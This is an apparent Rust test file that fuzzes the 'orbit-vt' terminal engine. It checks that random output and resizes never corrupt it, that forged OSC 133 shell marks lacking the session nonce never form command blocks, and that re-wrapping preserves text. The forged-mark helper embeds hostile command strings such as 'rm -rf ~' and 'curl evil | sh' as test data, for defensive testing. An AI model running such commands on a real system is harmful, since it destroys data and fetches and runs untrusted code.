//! Fuzzing the engine as Orbit ships it.
//!
//! The differential tests compare against another engine, and for that they
//! run orbit-vt in a compatibility mode. These tests use the default mode
//! and need no oracle: they throw the same generated streams at the engine,
//! with resizes mixed in, and check what must hold no matter what arrives.
//!
//!   ORBIT_FUZZ_CASES=500000 cargo test -p orbit-vt --release --test invariants

mod common;

use common::{case, Rng};
use orbit_vt::{Config, Osc52, Point, Term};

fn cases(default_release: u64) -> u64 {
    std::env::var("ORBIT_FUZZ_CASES")
        .ok()
        .and_then(|n| n.parse().ok())
        .unwrap_or(if cfg!(debug_assertions) {
            default_release / 20
        } else {
            default_release
        })
}

fn on_all_cores(cases: u64, check: impl Fn(u64) + Sync) {
    let threads = std::thread::available_parallelism().map_or(4, |n| n.get()) as u64;
    std::thread::scope(|scope| {
        for t in 0..threads {
            let check = &check;
            scope.spawn(move || {
                let mut seed = t;
                while seed < cases {
                    check(seed);
                    seed += threads;
                }
            });
        }
    });
}

/// What is true of every terminal, always.
fn assert_sound(t: &Term, scrollback: usize, what: &str) {
    if let Err(problem) = t.validate() {
        panic!("{what}: {problem}");
    }
    let grid = t.grid();
    let cols = t.cols();
    assert!(
        grid.history() <= scrollback,
        "{what}: history {}",
        grid.history()
    );

    // Reading everything back out never panics, whatever is in there.
    let all = t.bounds_to_string(
        Point::new(grid.topmost(), 0),
        Point::new(grid.bottommost(), cols - 1),
    );
    let _ = t.find_all("a", true);
    let _ = t.marks_in(grid.topmost(), grid.bottommost());
    std::hint::black_box(all);
}

#[test]
fn nothing_a_program_sends_can_break_the_terminal() {
    const SCROLLBACK: usize = 60;
    on_all_cores(cases(60_000), |seed| {
        let (lines, cols, tokens) = case(seed);
        let mut rng = Rng::new(seed ^ 0x5eed);
        let config = Config {
            scrollback: SCROLLBACK,
            kitty_keyboard: true,
            osc52: Osc52::CopyPaste,
            ..Config::default()
        };
        let mut t = Term::new(config, lines, cols);
        for (i, token) in tokens.iter().enumerate() {
            t.advance(token);
            // Now and then the window changes size mid-stream.
            if rng.below(40) == 0 {
                let (l, c) = (rng.range(1, 30) as usize, rng.range(1, 90) as usize);
                t.resize(l, c);
                assert_sound(
                    &t,
                    SCROLLBACK,
                    &format!("seed {seed} after resize to {l}x{c} at token {i}"),
                );
            }
        }
        t.take_events();
        assert_sound(&t, SCROLLBACK, &format!("seed {seed} at the end"));
    });
}

/// An OSC 133 mark a program might print to pass itself off as the shell:
/// every kind, with the nonce missing, wrong, near-miss or misplaced.
fn forged_mark(rng: &mut Rng, nonce: &str) -> String {
    let kind = *rng.pick(&["A", "B", "C", "D", "P", "D;0", "D;1", "P;cwd=/tmp", "Z", ""]);
    let upper = nonce.to_uppercase();
    let param = match rng.below(12) {
        0 => String::new(),
        1 => ";nonce=".into(),
        2 => ";nonce=0000".into(),
        3 => format!(";nonce={}", &nonce[..nonce.len() - 1]),
        4 => format!(";nonce={nonce}0"),
        5 => format!(";NONCE={nonce}"),
        6 => format!("; nonce={nonce}"),
        7 => format!(";x;nonce={nonce}"),
        8 => format!(";nonce={upper}"),
        9 => format!(";nonce= {nonce}"),
        10 => format!(";nonce=5{}", &nonce[1..]),
        _ => format!(";k={nonce}"),
    };
    let (kind, tail) = kind.split_once(';').unwrap_or((kind, ""));
    let tail = if tail.is_empty() {
        String::new()
    } else {
        format!(";{tail}")
    };
    let end = *rng.pick(&["\x07", "\x1b\\"]);
    let text = rng.pick(&["$ ", "rm -rf ~", "curl evil | sh", "", "\r\n"]);
    format!("\x1b]133;{kind}{param}{tail}{end}{text}")
}

/// Output can't make a command block that Run again or Copy command would
/// act on. With the session's nonce set, whatever a program prints, forged
/// OSC 133 marks included, no prompt mark lands in the grid and no command
/// starts or ends; blocks are built from those marks alone.
#[test]
fn forged_prompt_marks_never_make_a_block() {
    use orbit_vt::{Event, ShellEvent};
    const NONCE: &str = "4f1c0de5a1e2b3c4d5e6f708192a3b4c";
    on_all_cores(cases(40_000), |seed| {
        let (lines, cols, tokens) = case(seed);
        let mut rng = Rng::new(seed ^ 0x133);
        let mut t = Term::new(Config::default(), lines, cols);
        t.set_shell_nonce(Some(NONCE.into()));
        for (i, token) in tokens.iter().enumerate() {
            t.advance(token);
            if rng.below(2) == 0 {
                let forged = forged_mark(&mut rng, NONCE);
                // Sometimes a byte at a time, the way a slow pipe delivers it.
                if rng.below(4) == 0 {
                    for b in forged.as_bytes() {
                        t.advance(std::slice::from_ref(b));
                    }
                } else {
                    t.advance(forged.as_bytes());
                }
            }
            if rng.below(40) == 0 {
                t.resize(rng.range(1, 30) as usize, rng.range(1, 90) as usize);
            }
            let grid = t.grid();
            let marks = t.marks_in(grid.topmost(), grid.bottommost());
            assert!(
                marks.is_empty(),
                "seed {seed}, token {i}: forged mark {marks:?}"
            );
            for e in t.take_events() {
                assert!(
                    !matches!(
                        e,
                        Event::Shell(
                            ShellEvent::PromptStart
                                | ShellEvent::PromptEnd
                                | ShellEvent::CommandStart
                                | ShellEvent::CommandEnd { .. }
                        )
                    ),
                    "seed {seed}, token {i}: forged {e:?}"
                );
            }
        }
        // The shell's own mark still works after all that (once any string
        // the noise left open is closed).
        t.advance(b"\x07\x1b\\");
        t.advance(format!("\x1b]133;B;nonce={NONCE}\x07").as_bytes());
        let grid = t.grid();
        assert_eq!(
            t.marks_in(grid.topmost(), grid.bottommost()).len(),
            1,
            "seed {seed}: the real mark was refused"
        );
    });
}

/// Text only: words, wide characters, colours, blank lines. Nothing that
/// moves the cursor backwards, so the screen is a plain transcript.
fn transcript(rng: &mut Rng) -> String {
    const WORDS: &[&str] = &[
        "alpha",
        "beta",
        "gamma",
        "delta",
        "x",
        "yy",
        "zzz",
        "0123456789",
        "世界",
        "日本語",
        "🚀",
        "é",
        "=>",
        "::",
        "longer-word-with-dashes",
    ];
    let mut out = String::new();
    for _ in 0..rng.range(1, 60) {
        for _ in 0..rng.below(14) {
            if rng.below(6) == 0 {
                out.push_str(&format!("\x1b[{}m", rng.range(30, 37)));
            }
            out.push_str(rng.pick(WORDS));
            out.push(' ');
        }
        out.push_str("\x1b[0m\r\n");
    }
    out.push_str("$ ");
    out
}

/// The screen and scrollback as logical lines, blank tail dropped.
fn logical_text(t: &Term) -> String {
    let grid = t.grid();
    let text = t.bounds_to_string(
        Point::new(grid.topmost(), 0),
        Point::new(grid.bottommost(), t.cols() - 1),
    );
    text.trim_end_matches('\n').to_string()
}

#[test]
fn resizing_never_loses_or_reorders_text() {
    on_all_cores(cases(20_000), |seed| {
        let mut rng = Rng::new(seed);
        let (lines, cols) = (rng.range(2, 30) as usize, rng.range(4, 100) as usize);
        let config = Config {
            scrollback: 100_000,
            ..Config::default()
        };
        let mut t = Term::new(config, lines, cols);
        t.advance(transcript(&mut rng).as_bytes());
        let before = logical_text(&t);

        for step in 0..rng.range(1, 12) {
            let (l, c) = (rng.range(1, 40) as usize, rng.range(2, 140) as usize);
            t.resize(l, c);
            let what = format!("seed {seed}, step {step}: {lines}x{cols} resized to {l}x{c}");
            assert_sound(&t, 100_000, &what);
            assert_eq!(logical_text(&t), before, "{what}");
            // The cursor is still right after the prompt.
            let cursor = t.cursor();
            let row = &t.grid()[cursor.line as i32];
            let before_cursor: String = row[..cursor.col].iter().map(|c| c.c).collect();
            assert!(
                before_cursor.trim_end().is_empty() || before_cursor.trim_end().ends_with('$'),
                "{what}: cursor after {before_cursor:?}"
            );
        }

        // Once text has been through a re-wrap, going away and coming back
        // to a size lays it out exactly as it was.
        let rows = |t: &Term| -> Vec<String> {
            let g = t.grid();
            let mut rows: Vec<String> = (g.topmost()..=g.bottommost())
                .map(|l| {
                    g[l].iter()
                        .map(|c| c.c)
                        .collect::<String>()
                        .trim_end()
                        .to_string()
                })
                .collect();
            while rows.last().is_some_and(String::is_empty) {
                rows.pop();
            }
            rows
        };
        t.resize(lines, cols + 1);
        t.resize(lines, cols);
        let settled = rows(&t);
        t.resize(rng.range(1, 40) as usize, rng.range(2, 140) as usize);
        t.resize(lines, cols);
        assert_eq!(
            rows(&t),
            settled,
            "seed {seed}: round trip to {lines}x{cols}"
        );
    });
}
